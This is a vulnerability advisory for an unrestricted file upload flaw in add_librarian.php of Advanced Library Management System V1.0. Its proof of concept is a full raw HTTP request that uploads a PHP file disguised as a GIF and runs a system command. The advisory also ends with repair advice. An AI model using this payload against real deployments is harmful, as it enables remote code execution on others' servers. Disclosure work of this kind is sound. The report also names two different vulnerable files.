# Advanced Library Management System V1.0 add_librarian.php Unrestricted Upload

# NAME OF AFFECTED PRODUCT(S)

- Advanced Library Management System

## Vendor Homepage

- [Advanced Library Management System Project in PHP with Barcode | Projectworlds](https://projectworlds.com/advanced-library-management-system-project-in-php-with-barcode/)

# AFFECTED AND/OR FIXED VERSION(S)

## submitter

- Mengxia Zhang
## Vulnerable File

- userprofile.php

## VERSION(S)

- V1.0

## Software Link

- [Advanced Library Management System Project in PHP with Barcode | Projectworlds](https://projectworlds.com/advanced-library-management-system-project-in-php-with-barcode/)

# PROBLEM TYPE

## Vulnerability Type

- Unrestricted Upload

## Root Cause

- In of the add_librarian.php file, the input obtained through $_FILES is directly used to determine the storage location of the file without verification or cleaning. The specific code snippet is as follows:

  ![image-20251022175904454](assets/image-20251022175904454.png)

## Impact

- Attackers can exploit this vulnerability for unrestricted uploads, which may lead to file overwrite, file injection, directory traversal attacks, and denial of service attacks. Remote attacks may also result in RCE

# DESCRIPTION

- discovered that the file upload operation was triggered of the 'add_librarian.php' file and the uploaded file was received using the '$_FILES' variable. Due to the lack of appropriate input validation and cleaning, remote attackers can pass malicious payloads through this file upload feature, resulting in unrestricted file uploads, which may further lead to remote code execution (RCE).

# Vulerability details and POC

## Payload:

```
POST http://10.151.161.83:8822/add_librarian.php HTTP/1.1
Host: 10.151.161.83:8822
Content-Length: 43995
Cache-Control: max-age=0
Origin: http://10.151.161.83:8822
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarywzLA8NJN3zAdCUQE
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://10.151.161.83:8822/add_librarian.php
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Cookie: PHPSESSID=okjv80qgssrm1kl76l9ft762f6
Connection: keep-alive

------WebKitFormBoundarywzLA8NJN3zAdCUQE
Content-Disposition: form-data; name="firstname"

123
------WebKitFormBoundarywzLA8NJN3zAdCUQE
Content-Disposition: form-data; name="middlename"

1
------WebKitFormBoundarywzLA8NJN3zAdCUQE
Content-Disposition: form-data; name="lastname"

123
------WebKitFormBoundarywzLA8NJN3zAdCUQE
Content-Disposition: form-data; name="adhaar_id"

2
------WebKitFormBoundarywzLA8NJN3zAdCUQE
Content-Disposition: form-data; name="email_id"

3
------WebKitFormBoundarywzLA8NJN3zAdCUQE
Content-Disposition: form-data; name="contact"

9999999999
------WebKitFormBoundarywzLA8NJN3zAdCUQE
Content-Disposition: form-data; name="username"

123
------WebKitFormBoundarywzLA8NJN3zAdCUQE
Content-Disposition: form-data; name="password"

123
------WebKitFormBoundarywzLA8NJN3zAdCUQE
Content-Disposition: form-data; name="confirm_password"

123
------WebKitFormBoundarywzLA8NJN3zAdCUQE
Content-Disposition: form-data; name="image"; filename="[000000000.php"
Content-Type: image/jpeg

GIF89a
<?php system("ipconfig")?>
------WebKitFormBoundarywzLA8NJN3zAdCUQE
Content-Disposition: form-data; name="submit"


------WebKitFormBoundarywzLA8NJN3zAdCUQE--

```

![image-20251022175940525](assets/image-20251022175940525.png)

# I successfully executed the PHP script on the burpsuite

![image-20251022180002586](assets/image-20251022180002586.png)

# Suggested repair

1. Strictly validate file types using a whitelist of allowed extensions and verify MIME types.
2. Verify file content by checking file signatures to confirm actual types and reject files with malicious scripts.
3. Sanitize filenames by generating random unique names and stripping special characters to prevent path traversal.
4. Restrict file sizes by setting server-side upload limits via configuration.
5. Store files securely, preferably outside the web root; if web-accessible, restrict script execution in the upload directory.